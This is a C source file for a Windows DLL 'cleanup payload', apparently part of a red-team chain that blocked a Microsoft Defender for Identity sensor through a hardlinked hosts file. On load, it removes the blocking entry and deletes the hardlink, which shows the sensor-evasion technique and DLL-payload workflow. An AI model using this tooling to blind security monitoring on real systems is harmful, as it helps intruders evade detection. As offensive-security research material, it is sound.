// cleanup_payload.c
// 
// Cleanup payload that removes MDI sensor blocking entry from hosts file
// Only acts if the hardlink file exists - never touches original hosts directly
//
// Compile on Kali: x86_64-w64-mingw32-gcc -shared -o cleanup_payload.dll cleanup_payload.c
//
// This will:
// 1. Check if hardlink exists (C:\Windows\System32\drivers\etc\links)
// 2. If exists, read content and remove the malicious entry
// 3. Delete the hardlink file

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define HOSTS_LINK "C:\\Windows\\System32\\drivers\\etc\\links"
#define MARKER "redbear96sensorapi.atp.azure.com"

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Safety check: Only proceed if hardlink exists
        DWORD attrs = GetFileAttributesA(HOSTS_LINK);
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            // Hardlink doesn't exist, do nothing
            return TRUE;
        }
        
        // Read the entire file
        FILE* f = fopen(HOSTS_LINK, "r");
        if (!f) return TRUE;
        
        // Get file size
        fseek(f, 0, SEEK_END);
        long fileSize = ftell(f);
        fseek(f, 0, SEEK_SET);
        
        if (fileSize <= 0 || fileSize > 1024 * 1024) {  // Max 1MB safety
            fclose(f);
            return TRUE;
        }
        
        // Allocate buffer for content
        char* content = (char*)malloc(fileSize + 1);
        if (!content) {
            fclose(f);
            return TRUE;
        }
        
        // Read content
        size_t bytesRead = fread(content, 1, fileSize, f);
        content[bytesRead] = '\0';
        fclose(f);
        
        // Allocate buffer for cleaned content
        char* cleaned = (char*)malloc(fileSize + 1);
        if (!cleaned) {
            free(content);
            return TRUE;
        }
        cleaned[0] = '\0';
        
        // Process line by line
        BOOL modified = FALSE;
        char* line = strtok(content, "\n");
        
        while (line != NULL) {
            // Remove \r if present
            size_t len = strlen(line);
            if (len > 0 && line[len-1] == '\r') {
                line[len-1] = '\0';
                len--;
            }
            
            // Check if this line contains the marker
            if (strstr(line, MARKER) != NULL) {
                // Skip this line (remove it)
                modified = TRUE;
            } else if (len > 0) {
                // Keep this line
                strcat(cleaned, line);
                strcat(cleaned, "\r\n");
            }
            
            line = strtok(NULL, "\n");
        }
        
        // Write cleaned content back if modified
        if (modified) {
            f = fopen(HOSTS_LINK, "w");
            if (f) {
                fputs(cleaned, f);
                fclose(f);
            }
        }
        
        free(content);
        free(cleaned);
        
        // Delete the hardlink file
        DeleteFileA(HOSTS_LINK);
    }
    return TRUE;
}